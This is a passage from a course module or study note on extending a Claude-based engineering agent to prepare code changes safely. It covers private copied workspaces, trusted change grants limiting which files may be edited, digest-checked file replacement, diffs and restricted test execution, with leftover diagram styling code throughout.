---
status: learning
tags: [ai-engineering, anthropic, ccaf]
updated: 2026-12
---

CLAUDE ARCHITECT · WEEK 8 · MODULE 4

# Sandboxed Code Changes, Patch Management & Test Verification

Deep Dive · Python · Isolated Workspaces · Write Authorization · SHA-256 · Diffs · Test Execution · Rollback · Security Testing

In Modules 2 and 3, we built a bounded Claude execution kernel and secure, read-only repository tools. Now we're extending the agent from investigating code to preparing changes.

This is a major increase in authority.

Reading source code can disclose sensitive information. Writing code can additionally introduce defects, overwrite work, or affect later software execution. Running tests is more consequential still: a test subprocess may execute arbitrary code, access the environment, or communicate with external systems unless the operating system prevents it.

Our design therefore introduces a separate, explicitly authorized change workflow.

> Core principle: Claude may propose a code change, but trusted software must restrict where it is applied, establish what changed, execute verification under appropriate isolation, and determine whether the resulting patch is acceptable.

## Updated runnable Python project

Engineering Investigation Agent — Module 4

Complete cumulative project · Modules 2–4 · Python 3.11+

64 automated tests passed

Download the updated Python project ZIP

Includes the original execution kernel, Claude adapter, secure repository tools, new change-workspace implementation, trusted test-runner interfaces, offline demonstrations, documentation, and regression tests.

I executed the full test suite and both repository and change-workflow demonstrations. The package was also checked for ZIP integrity.

The most important limitation: private workspace editing is implemented, but secure execution of arbitrary untrusted tests requires an external hardened container or VM runner. The included local subprocess runner is explicitly opt-in for trusted fixtures only; tests are disabled by default.

# Part 1 — Why code changes need a different architecture

Our running task is:

> Investigate the missing tenant filter, prepare an isolated fix, run relevant tests, and return the proposed patch. Do not modify the original repository, merge, or deploy.

A read-only agent cannot satisfy the implementation portion of that request.

But giving Claude unrestricted filesystem tools would be excessive.

Instead, we separate the work into stages.

\#chatgpt-mermaid-\_r_2hd\_{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;fill:rgb(13, 13, 13);}@keyframes edge-animation-frame{from{stroke-dashoffset:0;}}@keyframes dash{to{stroke-dashoffset:0;}}#chatgpt-mermaid-\_r_2hd\_ .edge-animation-slow{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 50s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2hd\_ .edge-animation-fast{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 20s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2hd\_ .error-icon{fill:rgb(243, 243, 243);}#chatgpt-mermaid-\_r_2hd\_ .error-text{fill:rgb(13, 13, 13);stroke:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2hd\_ .edge-thickness-normal{stroke-width:1px;}#chatgpt-mermaid-\_r_2hd\_ .edge-thickness-thick{stroke-width:3.5px;}#chatgpt-mermaid-\_r_2hd\_ .edge-pattern-solid{stroke-dasharray:0;}#chatgpt-mermaid-\_r_2hd\_ .edge-thickness-invisible{stroke-width:0;fill:none;}#chatgpt-mermaid-\_r_2hd\_ .edge-pattern-dashed{stroke-dasharray:3;}#chatgpt-mermaid-\_r_2hd\_ .edge-pattern-dotted{stroke-dasharray:2;}#chatgpt-mermaid-\_r_2hd\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2hd\_ .marker.cross{stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2hd\_ svg{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;}#chatgpt-mermaid-\_r_2hd\_ p{margin:0;}#chatgpt-mermaid-\_r_2hd\_ .label{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2hd\_ .cluster-label text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2hd\_ .cluster-label span{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2hd\_ .cluster-label span p{background-color:transparent;}#chatgpt-mermaid-\_r_2hd\_ .label text,#chatgpt-mermaid-\_r_2hd\_ span{fill:rgb(13, 13, 13);color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2hd\_ .node rect,#chatgpt-mermaid-\_r_2hd\_ .node circle,#chatgpt-mermaid-\_r_2hd\_ .node ellipse,#chatgpt-mermaid-\_r_2hd\_ .node polygon,#chatgpt-mermaid-\_r_2hd\_ .node path{fill:rgb(222, 234, 251);stroke:rgb(83, 154, 248);stroke-width:1px;}#chatgpt-mermaid-\_r_2hd\_ .rough-node .label text,#chatgpt-mermaid-\_r_2hd\_ .node .label text,#chatgpt-mermaid-\_r_2hd\_ .image-shape .label,#chatgpt-mermaid-\_r_2hd\_ .icon-shape .label{text-anchor:middle;}#chatgpt-mermaid-\_r_2hd\_ .node .katex path{fill:#000;stroke:#000;stroke-width:1px;}#chatgpt-mermaid-\_r_2hd\_ .rough-node .label,#chatgpt-mermaid-\_r_2hd\_ .node .label,#chatgpt-mermaid-\_r_2hd\_ .image-shape .label,#chatgpt-mermaid-\_r_2hd\_ .icon-shape .label{text-align:center;}#chatgpt-mermaid-\_r_2hd\_ .node.clickable{cursor:pointer;}#chatgpt-mermaid-\_r_2hd\_ .root .anchor path{fill:rgb(143, 143, 143)!important;stroke-width:0;stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2hd\_ .arrowheadPath{fill:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2hd\_ .edgePath .path{stroke:rgb(143, 143, 143);stroke-width:1px;}#chatgpt-mermaid-\_r_2hd\_ .flowchart-link{stroke:rgb(143, 143, 143);fill:none;}#chatgpt-mermaid-\_r_2hd\_ .edgeLabel{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2hd\_ .edgeLabel p{background-color:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2hd\_ .edgeLabel rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2hd\_ .labelBkg{background-color:rgba(252, 252, 252, 0.5);}#chatgpt-mermaid-\_r_2hd\_ .cluster rect{fill:rgb(243, 243, 243);stroke:rgba(0, 0, 0, 0.1);stroke-width:1px;}#chatgpt-mermaid-\_r_2hd\_ .cluster text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2hd\_ .cluster span{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2hd\_ div.mermaidTooltip{position:absolute;text-align:center;max-width:200px;padding:2px;font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:12px;background:rgb(243, 243, 243);border:1px solid rgba(0, 0, 0, 0.1);border-radius:2px;pointer-events:none;z-index:100;}#chatgpt-mermaid-\_r_2hd\_ .flowchartTitleText{text-anchor:middle;font-size:18px;fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2hd\_ rect.text{fill:none;stroke-width:0;}#chatgpt-mermaid-\_r_2hd\_ .icon-shape,#chatgpt-mermaid-\_r_2hd\_ .image-shape{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2hd\_ .icon-shape p,#chatgpt-mermaid-\_r_2hd\_ .image-shape p{background-color:rgb(252, 252, 252);padding:2px;}#chatgpt-mermaid-\_r_2hd\_ .icon-shape .label rect,#chatgpt-mermaid-\_r_2hd\_ .image-shape .label rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2hd\_ .label-icon{display:inline-block;height:1em;overflow:visible;vertical-align:-0.125em;}#chatgpt-mermaid-\_r_2hd\_ .node .label-icon path{fill:currentColor;stroke:revert;stroke-width:revert;}#chatgpt-mermaid-\_r_2hd\_ .node .neo-node{stroke:rgb(83, 154, 248);}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].node rect,#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].cluster rect,#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].node polygon{stroke:url(#chatgpt-mermaid-\_r_2hd\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].swimlane.cluster rect{filter:none;}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].node path{stroke:url(#chatgpt-mermaid-\_r_2hd\_-gradient);stroke-width:1px;}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].node .outer-path{filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].node .neo-line path{stroke:rgb(83, 154, 248);filter:none;}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].node circle{stroke:url(#chatgpt-mermaid-\_r_2hd\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].node circle .state-start{fill:#000000;}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].icon-shape .icon{fill:url(#chatgpt-mermaid-\_r_2hd\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2hd\_ [data-look="neo"].icon-shape .icon-neo path{stroke:url(#chatgpt-mermaid-\_r_2hd\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2hd\_ .node text{font-size:14px;font-weight:600;letter-spacing:normal;fill:rgb(0, 79, 153);}#chatgpt-mermaid-\_r_2hd\_ .edgeLabels text{font-size:13px;font-weight:600;letter-spacing:-0.08px;fill:rgb(0, 79, 153);}#chatgpt-mermaid-\_r_2hd\_ .node tspan[font-weight="normal"],#chatgpt-mermaid-\_r_2hd\_ .edgeLabels tspan[font-weight="normal"]{font-weight:600;}#chatgpt-mermaid-\_r_2hd\_ .edgeLabel .label rect{opacity:1;rx:13px;ry:13px;fill:rgb(245, 250, 255);stroke:rgb(206, 219, 229);stroke-width:1px;}#chatgpt-mermaid-\_r_2hd\_ .node rect,#chatgpt-mermaid-\_r_2hd\_ .node circle,#chatgpt-mermaid-\_r_2hd\_ .node ellipse,#chatgpt-mermaid-\_r_2hd\_ .node polygon,#chatgpt-mermaid-\_r_2hd\_ .node path{fill:rgb(229, 243, 255);stroke:rgba(0, 0, 0, 0.1);stroke-width:1px;}#chatgpt-mermaid-\_r_2hd\_ .node rect{rx:16px;ry:16px;}#chatgpt-mermaid-\_r_2hd\_ .mermaid-decision .label-container{fill:rgb(245, 250, 255);stroke:rgb(206, 219, 229);stroke-dasharray:2px,2px;}#chatgpt-mermaid-\_r_2hd\_ .edgePaths .flowchart-link{stroke:rgb(143, 143, 143);stroke-width:1px;stroke-linecap:round;stroke-linejoin:round;}#chatgpt-mermaid-\_r_2hd\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2hd\_ :root{--mermaid-font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;}Authorized Change RequestTrusted Change GrantImmutable RepositorySnapshotPrivate Writable WorkspaceClaude AgentPatch ProposalMandatory Write PolicyNo ChangeBounded File ReplacementTrusted Diff & ManifestApproved Test RunnerIndependent VerificationPatch Artifact for ReviewRollback / CleanupDenyPermit

The key is that the model does not control the protected original repository.

It also cannot choose an arbitrary command to execute.

## 1.1 Five different authorities

| Authority | Example                                         | Owner                         |
| --------- | ----------------------------------------------- | ----------------------------- |
| Read      | Inspect `src/auth.py`                           | Repository policy             |
| Write     | Replace an approved file in a private workspace | Change grant and write policy |
| Execute   | Run a named approved test suite                 | Test-runner policy            |
| Merge     | Incorporate changes into a protected branch     | Separate approval/workflow    |
| Deploy    | Change the production service                   | Protected operation gateway   |

These are not interchangeable.

An engineer requesting an isolated patch has not necessarily authorized the agent to merge or deploy it.

## 1.2 Why isolated editing is valuable

The original repository is the baseline against which changes are evaluated.

By keeping it immutable, we can establish:

- Exactly which revision was investigated.
- Which files were changed.
- What their contents were before and after.
- Whether the changes can be rolled back.
- Whether tests were run against the corresponding patch.

This provides a foundation for reproducibility and audit.

# Part 2 — The new architecture

Module 4 extends Module 3 rather than replacing it.

```text

engineering-investigation-agent/
├── src/eia/
│   ├── kernel.py                 # Existing execution kernel
│   ├── claude_adapter.py         # Existing Claude integration
│   ├── repository.py             # Existing secure read-only access
│   ├── secure_tools.py           # Existing repository policy
│   ├── context.py                # Existing context builder
│   ├── report.py                 # Existing report validation
│   ├── application.py            # Existing read-only composition
│   │
│   ├── workspace.py              # NEW private change workspace
│   ├── change_tools.py           # NEW write schemas and policy
│   ├── test_runner.py            # NEW controlled test execution
│   └── change_application.py     # NEW change-mode composition
│
├── examples/
│   ├── fake_demo.py
│   ├── repository_demo.py
│   ├── live_repository.py
│   └── change_demo.py            # NEW
│
├── tests/
│   ├── test_kernel.py
│   ├── test_repository_security.py
│   ├── test_claude_adapter_contract.py
│   └── test_change_workflow.py   # NEW
│
└── docs/
    ├── ARCHITECTURE.md
    ├── SECURITY.md
    ├── CHANGE_ARCHITECTURE.md    # NEW
    └── CHANGE_SECURITY.md        # NEW


```

The new change-mode application exposes three additional model-facing tools:

| Tool              | Operation                                                                |
| ----------------- | ------------------------------------------------------------------------ |
| `workspace_apply` | Replace an explicitly authorized existing file using its current SHA-256 |
| `workspace_diff`  | Generate a bounded unified diff against the immutable snapshot           |
| `tests_run`       | Request a named, trusted preconfigured test suite                        |

There is deliberately no model-facing `shell_execute`, `git_push`, `git_merge`, or `deploy_production` tool.

# Part 3 — The trusted change grant

A tool allowlist alone cannot establish whether a particular file may be modified.

For example, an agent could have permission to use `workspace_apply` but should still be prevented from editing `.env`, another tenant's repository, or a file unrelated to the authorized change.

Therefore, Module 4 introduces a trusted change grant.

## 3.1 Grant contract

```python
@dataclass(frozen=True)
class ChangeGrant:
    grant_id: str
    subject: str
    tenant_id: str
    repository_id: str
    source_revision: str
    run_id: str
    allowed_paths: frozenset[str]
    max_changed_files: int = 6
    max_file_bytes: int = 32_000
```

A grant binds a specific actor and run to a specific repository and revision.

It also identifies exactly which existing files may change.

## 3.2 Example grant

```python
grant = ChangeGrant(    grant_id="change-001",    subject="engineer-123",    tenant_id="tenant-A",    repository_id="payments",    source_revision="abc123",    run_id="run-500",    allowed_paths=frozenset({        "src/invoices.py",        "tests/test_tenant_isolation.py",    }),    max_changed_files=2,    max_file_bytes=32_000,)

```

The grant must be constructed by trusted application code following authentication and authorization.

It cannot be accepted from a model-generated tool argument.

## 3.3 Permission intersection

A write is permitted only when the relevant conditions agree:

\\[ \begin{aligned} \text{Permit Write}={}& \text{Authenticated Principal}\\\ &\land \text{Matching Change Grant}\\\ &\land \text{Run Allows Write Tool}\\\ &\land \text{Required Write Scope}\\\ &\land \text{Approved Existing Path}\\\ &\land \text{Valid File Content and Size}\\\ &\land \text{Current Expected Digest} \end{aligned} \\]

This is the practical implementation of the permission-inheritance rules learned in Week 7, Module 2.

A model can propose a file modification.

It cannot expand its own file allowlist.

# Part 4 — Isolated writable workspaces

The original repository snapshot should remain unchanged.

Our implementation creates a private temporary workspace and copies approved repository content into it.

\#chatgpt-mermaid-\_r_2i4\_{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;fill:rgb(13, 13, 13);}@keyframes edge-animation-frame{from{stroke-dashoffset:0;}}@keyframes dash{to{stroke-dashoffset:0;}}#chatgpt-mermaid-\_r_2i4\_ .edge-animation-slow{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 50s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2i4\_ .edge-animation-fast{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 20s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2i4\_ .error-icon{fill:rgb(243, 243, 243);}#chatgpt-mermaid-\_r_2i4\_ .error-text{fill:rgb(13, 13, 13);stroke:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2i4\_ .edge-thickness-normal{stroke-width:1px;}#chatgpt-mermaid-\_r_2i4\_ .edge-thickness-thick{stroke-width:3.5px;}#chatgpt-mermaid-\_r_2i4\_ .edge-pattern-solid{stroke-dasharray:0;}#chatgpt-mermaid-\_r_2i4\_ .edge-thickness-invisible{stroke-width:0;fill:none;}#chatgpt-mermaid-\_r_2i4\_ .edge-pattern-dashed{stroke-dasharray:3;}#chatgpt-mermaid-\_r_2i4\_ .edge-pattern-dotted{stroke-dasharray:2;}#chatgpt-mermaid-\_r_2i4\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2i4\_ .marker.cross{stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2i4\_ svg{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;}#chatgpt-mermaid-\_r_2i4\_ p{margin:0;}#chatgpt-mermaid-\_r_2i4\_ .label{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2i4\_ .cluster-label text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2i4\_ .cluster-label span{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2i4\_ .cluster-label span p{background-color:transparent;}#chatgpt-mermaid-\_r_2i4\_ .label text,#chatgpt-mermaid-\_r_2i4\_ span{fill:rgb(13, 13, 13);color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2i4\_ .node rect,#chatgpt-mermaid-\_r_2i4\_ .node circle,#chatgpt-mermaid-\_r_2i4\_ .node ellipse,#chatgpt-mermaid-\_r_2i4\_ .node polygon,#chatgpt-mermaid-\_r_2i4\_ .node path{fill:rgb(222, 234, 251);stroke:rgb(83, 154, 248);stroke-width:1px;}#chatgpt-mermaid-\_r_2i4\_ .rough-node .label text,#chatgpt-mermaid-\_r_2i4\_ .node .label text,#chatgpt-mermaid-\_r_2i4\_ .image-shape .label,#chatgpt-mermaid-\_r_2i4\_ .icon-shape .label{text-anchor:middle;}#chatgpt-mermaid-\_r_2i4\_ .node .katex path{fill:#000;stroke:#000;stroke-width:1px;}#chatgpt-mermaid-\_r_2i4\_ .rough-node .label,#chatgpt-mermaid-\_r_2i4\_ .node .label,#chatgpt-mermaid-\_r_2i4\_ .image-shape .label,#chatgpt-mermaid-\_r_2i4\_ .icon-shape .label{text-align:center;}#chatgpt-mermaid-\_r_2i4\_ .node.clickable{cursor:pointer;}#chatgpt-mermaid-\_r_2i4\_ .root .anchor path{fill:rgb(143, 143, 143)!important;stroke-width:0;stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2i4\_ .arrowheadPath{fill:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2i4\_ .edgePath .path{stroke:rgb(143, 143, 143);stroke-width:1px;}#chatgpt-mermaid-\_r_2i4\_ .flowchart-link{stroke:rgb(143, 143, 143);fill:none;}#chatgpt-mermaid-\_r_2i4\_ .edgeLabel{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2i4\_ .edgeLabel p{background-color:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2i4\_ .edgeLabel rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2i4\_ .labelBkg{background-color:rgba(252, 252, 252, 0.5);}#chatgpt-mermaid-\_r_2i4\_ .cluster rect{fill:rgb(243, 243, 243);stroke:rgba(0, 0, 0, 0.1);stroke-width:1px;}#chatgpt-mermaid-\_r_2i4\_ .cluster text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2i4\_ .cluster span{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2i4\_ div.mermaidTooltip{position:absolute;text-align:center;max-width:200px;padding:2px;font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:12px;background:rgb(243, 243, 243);border:1px solid rgba(0, 0, 0, 0.1);border-radius:2px;pointer-events:none;z-index:100;}#chatgpt-mermaid-\_r_2i4\_ .flowchartTitleText{text-anchor:middle;font-size:18px;fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2i4\_ rect.text{fill:none;stroke-width:0;}#chatgpt-mermaid-\_r_2i4\_ .icon-shape,#chatgpt-mermaid-\_r_2i4\_ .image-shape{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2i4\_ .icon-shape p,#chatgpt-mermaid-\_r_2i4\_ .image-shape p{background-color:rgb(252, 252, 252);padding:2px;}#chatgpt-mermaid-\_r_2i4\_ .icon-shape .label rect,#chatgpt-mermaid-\_r_2i4\_ .image-shape .label rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2i4\_ .label-icon{display:inline-block;height:1em;overflow:visible;vertical-align:-0.125em;}#chatgpt-mermaid-\_r_2i4\_ .node .label-icon path{fill:currentColor;stroke:revert;stroke-width:revert;}#chatgpt-mermaid-\_r_2i4\_ .node .neo-node{stroke:rgb(83, 154, 248);}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].node rect,#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].cluster rect,#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].node polygon{stroke:url(#chatgpt-mermaid-\_r_2i4\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].swimlane.cluster rect{filter:none;}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].node path{stroke:url(#chatgpt-mermaid-\_r_2i4\_-gradient);stroke-width:1px;}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].node .outer-path{filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].node .neo-line path{stroke:rgb(83, 154, 248);filter:none;}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].node circle{stroke:url(#chatgpt-mermaid-\_r_2i4\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].node circle .state-start{fill:#000000;}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].icon-shape .icon{fill:url(#chatgpt-mermaid-\_r_2i4\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2i4\_ [data-look="neo"].icon-shape .icon-neo path{stroke:url(#chatgpt-mermaid-\_r_2i4\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2i4\_ .node text{font-size:14px;font-weight:600;letter-spacing:normal;fill:rgb(0, 79, 153);}#chatgpt-mermaid-\_r_2i4\_ .edgeLabels text{font-size:13px;font-weight:600;letter-spacing:-0.08px;fill:rgb(0, 79, 153);}#chatgpt-mermaid-\_r_2i4\_ .node tspan[font-weight="normal"],#chatgpt-mermaid-\_r_2i4\_ .edgeLabels tspan[font-weight="normal"]{font-weight:600;}#chatgpt-mermaid-\_r_2i4\_ .edgeLabel .label rect{opacity:1;rx:13px;ry:13px;fill:rgb(245, 250, 255);stroke:rgb(206, 219, 229);stroke-width:1px;}#chatgpt-mermaid-\_r_2i4\_ .node rect,#chatgpt-mermaid-\_r_2i4\_ .node circle,#chatgpt-mermaid-\_r_2i4\_ .node ellipse,#chatgpt-mermaid-\_r_2i4\_ .node polygon,#chatgpt-mermaid-\_r_2i4\_ .node path{fill:rgb(229, 243, 255);stroke:rgba(0, 0, 0, 0.1);stroke-width:1px;}#chatgpt-mermaid-\_r_2i4\_ .node rect{rx:16px;ry:16px;}#chatgpt-mermaid-\_r_2i4\_ .mermaid-decision .label-container{fill:rgb(245, 250, 255);stroke:rgb(206, 219, 229);stroke-dasharray:2px,2px;}#chatgpt-mermaid-\_r_2i4\_ .edgePaths .flowchart-link{stroke:rgb(143, 143, 143);stroke-width:1px;stroke-linecap:round;stroke-linejoin:round;}#chatgpt-mermaid-\_r_2i4\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2i4\_ :root{--mermaid-font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;}Immutable Source SnapshotTrusted Snapshot ReaderPrivate WorkspaceApply Bounded FileReplacementModified WorkspaceDiff Against OriginalPatch ManifestRollback

## 4.1 Workspace properties

The implementation:

- Creates a private temporary directory with restricted permissions.
- Copies bounded regular UTF-8 files from the trusted source snapshot.
- Excludes the same protected file categories handled by the Module 3 repository reader.
- Does not expose arbitrary file creation or deletion to Claude.
- Allows file replacement only for explicitly granted existing paths.
- Preserves original source content for diffing and rollback.
- Cleans up the private workspace at the end of its lifetime.

## 4.2 Why copying is useful initially

Copying is simple, deterministic, and easy to verify.

The source remains available as an immutable comparison point.

The trade-off is scalability: copying an entire large repository can consume significant time and disk capacity.

For large monorepos, a future implementation could use trusted copy-on-write snapshots, isolated worktrees, or filesystem layers with equivalent safety guarantees.

## 4.3 Workspace isolation is not process isolation

This distinction is essential.

A private temporary directory prevents the agent's authorized workspace tool from modifying the original repository.

It does not prevent arbitrary malicious code executed as the same operating-system user from accessing other files or network resources.

For untrusted test execution, we still require a separate OS isolation boundary.

# Part 5 — Patch application and compare-and-swap semantics

A naive file-editing tool might accept:

```json
{
  "path": "src/invoices.py",
  "content": "new file contents"
}

```

That leaves a serious problem: what happens if the file has changed since Claude last inspected it?

The model might accidentally overwrite newer work.

Module 4 avoids that by requiring the current file digest with each replacement request.

## 5.1 Compare-and-swap

\#chatgpt-mermaid-\_r_2ih\_{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;fill:rgb(13, 13, 13);}@keyframes edge-animation-frame{from{stroke-dashoffset:0;}}@keyframes dash{to{stroke-dashoffset:0;}}#chatgpt-mermaid-\_r_2ih\_ .edge-animation-slow{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 50s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2ih\_ .edge-animation-fast{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 20s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2ih\_ .error-icon{fill:rgb(243, 243, 243);}#chatgpt-mermaid-\_r_2ih\_ .error-text{fill:rgb(13, 13, 13);stroke:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2ih\_ .edge-thickness-normal{stroke-width:1px;}#chatgpt-mermaid-\_r_2ih\_ .edge-thickness-thick{stroke-width:3.5px;}#chatgpt-mermaid-\_r_2ih\_ .edge-pattern-solid{stroke-dasharray:0;}#chatgpt-mermaid-\_r_2ih\_ .edge-thickness-invisible{stroke-width:0;fill:none;}#chatgpt-mermaid-\_r_2ih\_ .edge-pattern-dashed{stroke-dasharray:3;}#chatgpt-mermaid-\_r_2ih\_ .edge-pattern-dotted{stroke-dasharray:2;}#chatgpt-mermaid-\_r_2ih\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2ih\_ .marker.cross{stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2ih\_ svg{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;}#chatgpt-mermaid-\_r_2ih\_ p{margin:0;}#chatgpt-mermaid-\_r_2ih\_ .label{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2ih\_ .cluster-label text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2ih\_ .cluster-label span{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2ih\_ .cluster-label span p{background-color:transparent;}#chatgpt-mermaid-\_r_2ih\_ .label text,#chatgpt-mermaid-\_r_2ih\_ span{fill:rgb(13, 13, 13);color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2ih\_ .node rect,#chatgpt-mermaid-\_r_2ih\_ .node circle,#chatgpt-mermaid-\_r_2ih\_ .node ellipse,#chatgpt-mermaid-\_r_2ih\_ .node polygon,#chatgpt-mermaid-\_r_2ih\_ .node path{fill:rgb(222, 234, 251);stroke:rgb(83, 154, 248);stroke-width:1px;}#chatgpt-mermaid-\_r_2ih\_ .rough-node .label text,#chatgpt-mermaid-\_r_2ih\_ .node .label text,#chatgpt-mermaid-\_r_2ih\_ .image-shape .label,#chatgpt-mermaid-\_r_2ih\_ .icon-shape .label{text-anchor:middle;}#chatgpt-mermaid-\_r_2ih\_ .node .katex 